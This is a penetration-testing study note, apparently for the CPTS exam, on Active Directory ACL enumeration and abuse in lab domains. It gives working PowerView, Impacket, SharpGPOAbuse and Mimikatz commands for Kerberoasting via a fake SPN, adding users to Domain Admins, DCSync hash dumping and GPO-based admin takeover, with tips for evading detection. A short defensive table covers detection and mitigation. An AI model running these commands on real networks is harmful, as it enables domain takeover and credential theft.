---
tags:
  - cpts
  - penetration-testing
  - active-directory
  - acl-abuse
  - powerview
  - sharpview
date: "2026-08-31"
status: complete
difficulty: intermediate
---

# Active Directory ACL Enumeration & Abuse
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ QREF_HUB]]

> **🎯 Objective:** Identify and exploit misconfigured Access Control Lists (ACLs) to chain permissions, escalate privileges, and compromise high-value targets without relying on traditional software vulnerabilities.

---

## 📋 Overview

Access Control Lists (ACLs) define who can do what to an Active Directory object. An ACL is made up of Access Control Entries (ACEs). Misconfigurations here create "attack chains" (e.g., User A controls Group B, which is a member of Domain Admins). 

**Key Concepts:**
- **DACL (Discretionary ACL):** Defines who is allowed/denied access. (Attacker focus).
- **SACL (System ACL):** Defines what access attempts are logged. (Defender focus).
- **Derivative Admins:** Users who gain admin rights indirectly through ACL abuse chains.

---

## 🔍 Phase 1: Discovery & Enumeration

### Targeted ACL Inspection (PowerView/SharpView)
```powershell
# Check all ACLs on a specific user (ResolveGUIDs makes rights human-readable)
Get-DomainObjectAcl -Identity harry.jones -Domain inlanefreight.local -ResolveGUIDs

# Check ACLs using built-in Windows cmdlets (slower, but no external tools needed)
(Get-ACL "AD:$((Get-ADUser daniel.carter).distinguishedname)").access | ? {$_.IdentityReference -eq "INLANEFREIGHT\cliff.moore"}

# loop the sids icarus
 Get-DomainObjectAcl -Identity joe.evans -Domain inlanefreight.local -ResolveGUIDs | where {$_.ActiveDirectoryRights -eq "GenericAll"} | select -Unique SecurityIdentifier | ForEach-Object { Convert-SidToName $_.SecurityIdentifier }  
```

### Broad Domain-Wide ACL Hunting
```powershell
# Find all objects with modification rights over non-built-in objects (The "Needle in a Haystack" search)
Find-InterestingDomainAcl -Domain inlanefreight.local -ResolveGUIDs | Export-Csv .\interesting_acls.csv -NoTypeInformation
```

### File Share ACL Enumeration
```powershell
# List shares on a target machine
Get-NetShare -ComputerName SQL01

# Check permissions on a specific share path
Get-PathAcl "\\SQL01\DB_backups"
```

---

## 💥 Phase 2: Vulnerability Identification (The Abusable Rights Matrix)

| ACL Right                     | Target Object | Impact / Abuse Potential                                                       | Severity           |
| ----------------------------- | ------------- | ------------------------------------------------------------------------------ | ------------------ |
| **ForceChangePassword**       | User          | Reset password without knowing the old one.                                    | High (Destructive) |
| **GenericAll / GenericWrite** | User          | Reset password, OR stealthily add SPN (Kerberoast) / disable PreAuth (AS-REP). | High               |
| **GenericAll / GenericWrite** | Group         | Add your controlled account to the group (e.g., Domain Admins).                | Critical           |
| **GenericAll / GenericWrite** | Computer      | Perform Resource-Based Constrained Delegation (RBCD).                          | Critical           |
| **WriteDacl**                 | Any Object    | Modify the object's ACL to grant yourself Full Control or DCSync rights.       | Critical           |
| **WriteOwner**                | Any Object    | Take ownership of the object, then use WriteDacl to grant yourself access.     | High               |
| **Replication Rights**        | Domain Root   | Perform DCSync to dump all domain password hashes.                             | Critical           |

---

## ⚔️ Phase 3: Exploitation & Abuse

### Attack Vector 1: Stealthy User Compromise (GenericWrite)
*Instead of resetting the password (which alerts the user), make the account Kerberoastable.*
```powershell
# 1. Add a fake SPN to the target user
Set-DomainObject -Identity target_user -Set @{'serviceprincipalname'='fake/spn'}

# 2. Perform Kerberoasting against the new SPN (using Impacket or Rubeus)
impacket-GetUserSPNs ignite.local/attacker:Password@1 -request-user target_user
```

### Attack Vector 2: Group Takeover (Add Members)
*Add your controlled account to a high-privilege group.*
```powershell
# PowerView
Add-DomainGroupMember -Identity "Domain Admins" -Members "your_compromised_user"

# Native Windows
net group "Domain Admins" your_compromised_user /add /domain
```

### Attack Vector 3: DCSync Rights Hunting & Execution
*Find who already has DCSync rights, or grant it to yourself via WriteDacl.*
```powershell
# 1. Find all SIDs with Replication rights on the domain root
$dcsync_sids = Get-ObjectACL "DC=inlanefreight,DC=local" -ResolveGUIDs | ? { ($_.ActiveDirectoryRights -match 'GenericAll') -or ($_.ObjectAceType -match 'Replication-Get')} | Select-Object -ExpandProperty SecurityIdentifier

# 2. Resolve SIDs to usernames
Convert-SidToName $dcsync_sids

# 3. Execute DCSync using a compromised account with these rights
impacket-secretsdump ignite.local/compromised_user:Password@1@192.168.1.11
```

### Attack Vector 4: GPO Abuse
*If you have Write permissions on a GPO linked to a target machine.*
```bash
# Use SharpGPOAbuse to add your user as a local admin on target machines via the GPO
SharpGPOAbuse.exe --AddComputerTask --TaskName "Update" --Author "NT AUTHORITY\SYSTEM" --Command "cmd.exe" --Arguments "/c net localgroup administrators attacker /add" --GPOName "Vulnerable_GPO"
```

---

## 🧠 Phase 4: Post-Exploitation & Cleanup

> [!WARNING] Destructive Action Cleanup
> If you forcefully changed a user's password to gain access, you should revert it to avoid detection and helpdesk tickets. If you later achieve DCSync access, you can restore the original password hash.

```powershell
# In Mimikatz (requires Debug/SeRestorePrivilege, typically via SYSTEM)
mimikatz # lsadump::setntlm /user:target_user /ntlm:<ORIGINAL_NTLM_HASH>
```

---

## 🗺️ Exam Mental Model

```text
Identify Target -> Check ACLs (Get-DomainObjectAcl) -> Find Abusable Right (GenericWrite/ForceChange) -> Execute Abuse (Add to Group / Kerberoast / RBCD) -> Cleanup
```

> [!SUCCESS] ACL Abuse Rule of Thumb
> Always prefer **stealthy** ACL abuse (e.g., setting an SPN for Kerberoasting) over **destructive** abuse (e.g., ForceChangePassword) unless absolutely necessary. Destructive actions generate immediate alerts and user complaints.

---

## 🛡️ Defensive Perspective

| Attack / Weakness | Detection | Mitigation |
|---|---|---|
| **ACL Modification** | Event ID 5136 (Directory Service Object Modified) | Regularly audit ACLs on high-value groups (Domain Admins, DnsAdmins) |
| **DCSync Abuse** | Event ID 4662 with `DS-Replication-Get-Changes` from a non-DC IP | Restrict replication rights strictly to actual Domain Controller computer accounts |
| **GPO Abuse** | Event ID 5136 on Group Policy Container objects; unexpected scheduled tasks | Restrict GPO modification to Tier 0 admins; monitor GPO changes |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **`Find-InterestingDomainAcl`** is your best friend for finding hidden, non-standard permissions across the domain.
> 2. **GenericWrite on a User** does not mean you *have* to reset their password. Adding an SPN for Kerberoasting is much stealthier.
> 3. **DCSync** requires three specific replication rights on the domain root. Hunt for accounts that already have them.

---

## 🔗 Related Topics

- [[🤝 14_Delegation]]
- [[🍖 11_Kerberoasting]] · [[🍖 10_ASREP_Roasting]]
- [[GPO Enums]]
- [[🩸 12_BloodHound]]

---

## 🧪 Practice

- [ ] Use `Find-InterestingDomainAcl` to identify a user with `GenericWrite` over another user.
- [ ] Practice adding a fake SPN to a user using `Set-DomainObject` and extracting the hash.
- [ ] Identify which accounts hold DCSync rights on the domain root using `Get-ObjectACL`.
- [ ] Check the ACLs of a shared folder using `Get-PathAcl` to see if `BUILTIN\Users` has write access.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ QREF_HUB]]  ·  Manual home → [[README]]

